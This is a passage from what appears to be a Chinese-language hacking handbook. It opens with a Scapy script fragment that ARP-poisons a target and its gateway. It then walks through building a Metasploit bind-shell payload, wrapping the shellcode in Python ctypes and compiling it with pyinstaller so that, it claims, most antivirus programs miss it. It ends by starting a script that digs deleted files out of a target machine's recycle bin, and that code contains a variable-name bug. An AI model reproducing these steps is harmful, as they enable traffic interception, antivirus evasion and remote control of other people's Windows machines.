

os.kill(os.getpid(), signal.SIGINT)
def get_mac(ip_address):
    responses, unanswered = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_address),
                                timeout=2, retry=10)
    # return the MAC address from a response
    for s, r in responses:
        return r[Ether].src
    return None

def poison_target(gateway_ip, gateway_mac, target_ip, target_mac):
    poison_target = ARP()
    poison_target.op = 2
    poison_target.psrc = gateway_ip
    poison_target.pdst = target_ip
    poison_target.hwdst = target_mac
    poison_gateway = ARP()
    poison_gateway.op = 2
    poison_gateway.psrc = target_ip
    poison_gateway.pdst = gateway_ip
    poison_gateway.hwdst = gateway_mac
    print "[*] Beginning the ARP poison. [CTRL-C to stop]"
    while True:
        try:
            send(poison_target)
            send(poison_gateway)
            time.sleep(2)
        except KeyboardInterrupt:
            restore_target(gateway_ip, gateway_mac, target_ip, target_mac)
            print "[*] ARP poison attack finished."
            return

## 第 11 章：可尝试的其他巧妙技巧

### 防止被防病毒软件检测

防病毒软件旨在检测系统中的可疑文件，例如病毒和恶意软件。但是，能够修改恶意软件的内容将使您能够绕过防病毒检测。

在本技巧中，您将学习如何使用名为 Metasploit 的 Kali Linux 组件创建恶意代码。该程序可以生成恶意软件，但大多数防病毒公司在将此软件编写的内容原样释放到计算机时，可以轻松识别其内容。为了创建防病毒软件无法拦截的恶意软件，您需要使用软件对将要创建的恶意软件进行调整。

### 创建您的恶意程序

启动 Kali Linux 并打开终端。运行此命令：

```
msfpayload -l | more
```

这样做将显示您可使用的漏洞利用，例如以下内容：

![](img/e2503b888eca150d659fb479fe9e4b80_83_0.png)

如果要绑定 shell 以创建端口监听器、在目标端口执行命令并创建自己的远程控制，请在 Kali Linux 终端中输入以下命令：

```
msfpayload windows/shell_bind_tcp X > shell.exe
```

```
ls -l shell.exe
```

您将得到以下输出，显示 Metasploit 已创建名为 shell.exe 的可执行文件，即您的恶意软件：

![](img/e2503b888eca150d659fb479fe9e4b80_83_1.png)

当然，任何明智的防病毒软件都会意识到这是一个不安全的文件，可能会危及目标计算机。

### 测试您的恶意软件

要查看您创建的 .exe 文件是否被识别为恶意软件，请通过 USB、电子邮件将其传输到安装有防病毒程序的另一台计算机，或将其拖到桌面上进行复制。几乎立即，已安装的防病毒软件就会捕获它，并像这样检测它：

![](img/e2503b888eca150d659fb479fe9e4b80_84_0.png)

现在，如果您要关闭防病毒软件并运行恶意软件，命令行将显示类似以下内容：

![](img/e2503b888eca150d659fb479fe9e4b80_84_1.png)

发生这种情况时，您可以使用另一台计算机实际控制安装了恶意软件的 Windows 机器。

要停止恶意软件，请在任务管理器中结束 shell.exe 文件或重启 PC。

### 使用 Python 编辑恶意软件

由于您的防病毒程序可以检测到您创建的恶意软件，您需要编辑恶意软件代码，以便绕过计算机的安全性。为此，请启动 Kali Linux 并在终端中输入以下命令字符串：

```
msfpayload windows/shell_bind_tcp C
```

您将看到先前运行的漏洞利用代码以十六进制代码形式显示。您需要做的是将此代码编译为 .exe 文件。为此，您只需在 Kali Linux 终端中输入以下命令字符串：

```
msfpayload windows/shell_bind_tcp C > shell
```

```
ls -l shell.py
```

输入此代码后，Kali Linux 将生成如下所示的文件：

![](img/e2503b888eca150d659fb479fe9e4b80_84_2.png)

此代码为 C 语言编写，这意味着您需要添加一些行。为此，请在 Kali Linux 终端中输入以下命令字符串：

```
nano shell.py
```

您将获得一个带有以下代码的文本编辑器：

![](img/e2503b888eca150d659fb479fe9e4b80_85_0.png)

导入系统库代码，以便从 Python 运行 C 程序。为此，请在代码开头添加以下行：

```
from ctypes import *
```

在初始十六进制代码行开头添加以下内容：

```
shellcode = (
```

之后，删除以下行：

```
unsigned char buf[]
```

您在 nano 文本编辑器中的代码应显示如下：

![](img/e2503b888eca150d659fb479fe9e4b80_86_0.png)

向下滚动并找到脚本末尾附近的分号。在其前面添加一个右括号。之后，在代码末尾添加以下行：

```
memorywithshell = create_string_buffer(shellcode, len(shellcode))
shell = cast(memorywithshell, CFUNCTYPE(c_void_p))
shell()
```

这样做后，您的屏幕上应该会出现以下内容：

![](img/e2503b888eca150d659fb479fe9e4b80_86_1.png)

要保存文件，请按 Ctrl + X，然后在提示符处按 Y。按 Enter 继续保存修改后的文件。

## 编译恶意软件并运行它

要运行修改后的恶意软件，您需要先对其进行编译。为此，请打开命令提示符，然后运行以下命令字符串：

```
pyinstaller --onefile --noconsole shell.py
```

这将创建一个名为“dist”的新文件夹。该文件夹内将包含名为 shell.exe 的修改后的恶意软件。要运行恶意软件，您只需打开文件夹并双击 shell.exe 文件即可。

Windows 防火墙可能会阻止程序的一些功能，因为它将尝试连接到远程服务器。通过选择“允许访问”来绕过该限制。之后，打开命令提示符，然后运行：

```
netstat -an | findstr 4444
```

这将显示一个监听端口，如下所示：

![](img/e2503b888eca150d659fb479fe9e4b80_87_0.png)

要停止监听器，只需打开任务管理器并结束名为 shell.exe 的进程即可。

使用您的防病毒软件检查您刚刚创建的恶意软件是否仍可被检测到。它应该能够绕过大多数已知的防病毒程序。

## 检索回收站中的已删除项目

如您已知，Windows 操作系统中的回收站用作特殊文件夹，用于存储用户删除的文件。这些文件被标记为从硬盘擦除，但并未实际删除。在较旧的 Windows 操作系统（Windows 98 及更早版本）中，这些文件存储在 C:\Recycled 目录中，而随后直到 Windows XP 的操作系统将这些文件存储在名为 C:\Recycler 的目录中。如果您使用的是 Windows 7 和 Vista，则您的文件存储在名为 C:\$Recycle.Bin 的目录中。

如果您清空了回收站，可能会认为移动到那里的所有文件都已完全消失。但是，在某些情况下，您可能希望恢复从回收站意外删除的文件，或者您可能希望进行“垃圾桶潜水”以恢复从目标计算机删除的重要文档。此代码将帮助您完成所有这些操作。

### 创建模块以帮助查找已删除的文件

当然，您会希望编写一个与操作系统无关的脚本，这样它在黑进不同操作系统时会很有用。为此，您需要编写一个函数，该函数将针对操作系统中所有可能包含已删除文件的目录进行测试，然后返回包含您希望利用的操作系统上存在的目录的信息：

```
import os
def returnDir():
    dirs=["C:\\Recycler\\","C:\\Recycled","C:\\$Recycle.Bin\\"]
    for recycle in dirs:
        if os.path.isdir(recycleDir):
            return recycleDir
    return None
```

一旦您成功找到目标回收站目录，接下来要做的就是查看其内容。查看找到的目录：

```
C:\>RECYCLER\dir /a
 Volume in drive C has no label.
 Volume Serial Number is BB2A-6E93
 Directory of C:\RECYCLER
04/12/2011  09:24 AM    <DIR>          .
04/12/2011  09:24 AM    <DIR>          ..
04/12/2011  09:24 AM    <DIR>          S-1-5-21-1275210071-1715567821-725345543-1005
04/12/2011  09:20 AM    <DIR>          S-1-5-21-1275210071-1715567821-725345543-500
            0 File(s)              0 bytes
            4 Dir(s)  30,700,670,976 bytes free
```

您会注意到以 500 或 1005 结尾的字符串 S-1-5-21-1275210071-1715567821-725345543-。这些字符串代表目标机器上的用户帐户。现在，您需要识别这些用户帐户，并找出您希望从中检索已删除项目的用户帐户。

